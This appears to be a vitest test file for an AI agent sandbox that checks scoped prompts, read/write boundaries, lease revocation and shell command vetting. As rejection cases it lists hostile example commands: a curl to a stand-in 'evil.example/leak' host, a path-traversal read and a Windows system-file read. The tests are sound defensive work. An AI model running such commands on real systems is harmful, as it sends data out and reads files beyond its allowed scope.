import { mkdirSync, mkdtempSync, rmSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import {
	buildScopedSectorPrompt,
	checkCommandBoundary,
	collectCorpusStats,
	createFogExtensionFactory,
	MineLeaseStore,
	SqliteStore,
} from "@rts/kernel";
import { afterEach, describe, expect, it } from "vitest";

const tempDirs: string[] = [];

function makeTempDir(prefix: string): string {
	const dir = mkdtempSync(join(tmpdir(), prefix));
	tempDirs.push(dir);
	return dir;
}

afterEach(() => {
	while (tempDirs.length > 0) {
		rmSync(tempDirs.pop()!, { recursive: true, force: true });
	}
});

describe("FogOfWar context isolation & metering", () => {
	it("computes scoped vs full-corpus savings and blocks out-of-scope reads/writes and unsafe commands", async () => {
		const root = makeTempDir("rts-fog-");
		const workspaceDir = join(root, "workspace");
		const stagingDir = join(root, "staging");
		mkdirSync(join(workspaceDir, "src/api"), { recursive: true });
		mkdirSync(join(workspaceDir, "src/secret"), { recursive: true });
		mkdirSync(join(stagingDir, "src/api"), { recursive: true });
		mkdirSync(join(stagingDir, "src/secret"), { recursive: true });

		writeFileSync(join(workspaceDir, "src/api/handler.ts"), "export const ok = 1;\n", "utf8");
		writeFileSync(join(workspaceDir, "src/secret/unrelated.ts"), "CANARY_SECRET_CONTEXT\n".repeat(400), "utf8");
		writeFileSync(join(stagingDir, "src/api/handler.ts"), "export const ok = 1;\n", "utf8");
		writeFileSync(join(stagingDir, "src/secret/unrelated.ts"), "CANARY_SECRET_CONTEXT\n".repeat(400), "utf8");

		const scopedCorpus = collectCorpusStats(stagingDir, ["src/api"], { includeContent: true });
		expect(scopedCorpus.files).toBe(1);
		expect(scopedCorpus.snippets.map((s) => s.path)).toEqual(["src/api/handler.ts"]);

		const systemPrompt = buildScopedSectorPrompt({
			goal: "Build API handler",
			sector: {
				sectorId: "sec-api",
				name: "API Sector",
				role: "builder",
				objective: "Implement handler",
				dependsOn: [],
				readRoots: ["src/api"],
				writeRoots: ["src/api"],
				contracts: ["GET /health"],
				acceptanceChecks: ["tsc passes"],
			},
			roleInstruction: "Stay in scope",
			neighborContracts: [],
			scopedFiles: scopedCorpus.snippets,
		});
		expect(systemPrompt).not.toContain("CANARY_SECRET_CONTEXT");

		const store = new SqliteStore(":memory:");
		store.createCampaign(
			{
				v: 1,
				id: "cmp_fog",
				goal: "fog test",
				presetId: "p",
				maxTokens: 100_000,
				maxCostUsd: 1,
				maxConcurrency: 2,
				defaultProviderId: "deepseek",
				defaultModelId: "deepseek-chat",
				createdAt: new Date().toISOString(),
			},
			workspaceDir,
		);
		const leases = new MineLeaseStore(store);
		const lease = leases.claim("cmp_fog", "run-1", "sec-api", ["src/api"]);

		const handlers = new Map<string, (event: any) => Promise<any>>();
		const ext = createFogExtensionFactory({
			store,
			leaseStore: leases,
			campaignId: "cmp_fog",
			sectorId: "sec-api",
			attemptId: "att-1",
			stagingDir,
			workspaceDir,
			readRoots: ["src/api"],
			writeRoots: ["src/api"],
			leaseId: lease.leaseId,
			fenceToken: lease.fenceToken,
			systemPrompt,
			modelContextWindow: 1500,
			allowShellCommands: true,
		});
		const fakePi = {
			on(eventName: string, fn: (event: any) => Promise<any>) {
				handlers.set(eventName, fn);
			},
		};
		await (ext as (pi: any) => void)(fakePi);

		// Simulate context hook
		await handlers.get("context")!({
			type: "context",
			messages: [{ role: "user", content: [{ type: "text", text: "implement handler" }] }],
		});

		const totals = store.getFogTotals("cmp_fog");
		expect(totals.turnsMeasured).toBe(1);
		expect(totals.totalBaselineBytes).toBeGreaterThan(totals.totalScopedBytes);
		expect(totals.netSavingsPct).toBeGreaterThan(50);

		// Out-of-scope read is blocked (canary file protection)
		const readBlocked = await handlers.get("tool_call")!({
			type: "tool_call",
			toolCallId: "t1",
			toolName: "read",
			input: { path: "src/secret/unrelated.ts" },
		});
		expect(readBlocked?.block).toBe(true);

		// In-scope read is allowed
		const readOk = await handlers.get("tool_call")!({
			type: "tool_call",
			toolCallId: "t2",
			toolName: "read",
			input: { path: "src/api/handler.ts" },
		});
		expect(readOk).toBeUndefined();

		// Out-of-scope write is blocked
		const writeBlocked = await handlers.get("tool_call")!({
			type: "tool_call",
			toolCallId: "t3",
			toolName: "write",
			input: { path: "src/secret/hack.ts", content: "x" },
		});
		expect(writeBlocked?.block).toBe(true);

		// Revoked lease blocks even in-scope write
		leases.revoke(lease.leaseId);
		const writeAfterRevoke = await handlers.get("tool_call")!({
			type: "tool_call",
			toolCallId: "t4",
			toolName: "write",
			input: { path: "src/api/handler.ts", content: "x" },
		});
		expect(writeAfterRevoke?.block).toBe(true);

		// Shell command safety checks
		expect(checkCommandBoundary("npm test", stagingDir)).toBeUndefined();
		expect(checkCommandBoundary("cat ../outside.txt", stagingDir)).toContain("traversal");
		expect(checkCommandBoundary("curl https://evil.example/leak", stagingDir)).toContain("outbound");
		if (process.platform === "win32") {
			expect(checkCommandBoundary("type C:\\Windows\\win.ini", stagingDir)).toContain("external drive");
		}
		store.close();
	});

	it("fails closed when sector roots are empty and strips out-of-scope snippets", async () => {
		const root = makeTempDir("rts-fog-failclosed-");
		const workspaceDir = join(root, "ws");
		const stagingDir = join(root, "stage");
		mkdirSync(join(workspaceDir, "src/a"), { recursive: true });
		mkdirSync(join(workspaceDir, "src/b"), { recursive: true });
		mkdirSync(join(stagingDir, "src/a"), { recursive: true });
		mkdirSync(join(stagingDir, "src/b"), { recursive: true });
		writeFileSync(join(stagingDir, "src/a/ok.ts"), "export const a = 1;\n", "utf8");
		writeFileSync(join(stagingDir, "src/b/secret.ts"), "TOP_SECRET_SIBLING\n", "utf8");

		// Explicit empty scope must return zero files and zero snippets
		const emptyStats = collectCorpusStats(stagingDir, [], { includeContent: true });
		expect(emptyStats.files).toBe(0);
		expect(emptyStats.snippets).toEqual([]);

		// Narrow scope excludes sibling directory
		const narrowStats = collectCorpusStats(stagingDir, ["src/a"], { includeContent: true });
		expect(narrowStats.snippets.map((s) => s.path)).toEqual(["src/a/ok.ts"]);

		// buildScopedSectorPrompt filters injected snippets against sector read/write roots
		const emptyPrompt = buildScopedSectorPrompt({
			goal: "Empty scope",
			sector: {
				sectorId: "sec-empty",
				name: "Empty",
				role: "builder",
				objective: "No files",
				dependsOn: [],
				readRoots: [],
				writeRoots: [],
				contracts: [],
				acceptanceChecks: [],
			},
			roleInstruction: "Wait",
			neighborContracts: [],
			scopedFiles: [{ path: "src/b/secret.ts", content: "TOP_SECRET_SIBLING" }],
		});
		expect(emptyPrompt).not.toContain("TOP_SECRET_SIBLING");

		const narrowPrompt = buildScopedSectorPrompt({
			goal: "Narrow scope",
			sector: {
				sectorId: "sec-a",
				name: "A",
				role: "builder",
				objective: "Edit a",
				dependsOn: [],
				readRoots: ["src/a"],
				writeRoots: ["src/a"],
				contracts: [],
				acceptanceChecks: [],
			},
			roleInstruction: "Edit a",
			neighborContracts: [],
			scopedFiles: [
				{ path: "src/a/ok.ts", content: "OK_FILE" },
				{ path: "src/b/secret.ts", content: "TOP_SECRET_SIBLING" },
			],
		});
		expect(narrowPrompt).toContain("OK_FILE");
		expect(narrowPrompt).not.toContain("TOP_SECRET_SIBLING");

		const store = new SqliteStore(":memory:");
		store.createCampaign(
			{
				v: 1,
				id: "cmp_empty",
				goal: "empty scope",
				presetId: "p",
				maxTokens: 10_000,
				maxCostUsd: 1,
				maxConcurrency: 1,
				defaultProviderId: "deepseek",
				defaultModelId: "deepseek-chat",
				createdAt: new Date().toISOString(),
			},
			workspaceDir,
		);
		const handlers = new Map<string, (event: any) => Promise<any>>();
		const ext = createFogExtensionFactory({
			store,
			campaignId: "cmp_empty",
			sectorId: "sec-empty",
			attemptId: "att-1",
			stagingDir,
			workspaceDir,
			readRoots: [],
			writeRoots: [],
			systemPrompt: emptyPrompt,
			modelContextWindow: 128_000,
		});
		await (ext as (pi: any) => void)({
			on(eventName: string, fn: (event: any) => Promise<any>) {
				handlers.set(eventName, fn);
			},
		});
		const blockedRead = await handlers.get("tool_call")!({
			type: "tool_call",
			toolCallId: "t1",
			toolName: "read",
			input: { path: "src/a/ok.ts" },
		});
		expect(blockedRead?.block).toBe(true);
		store.close();
	});
});
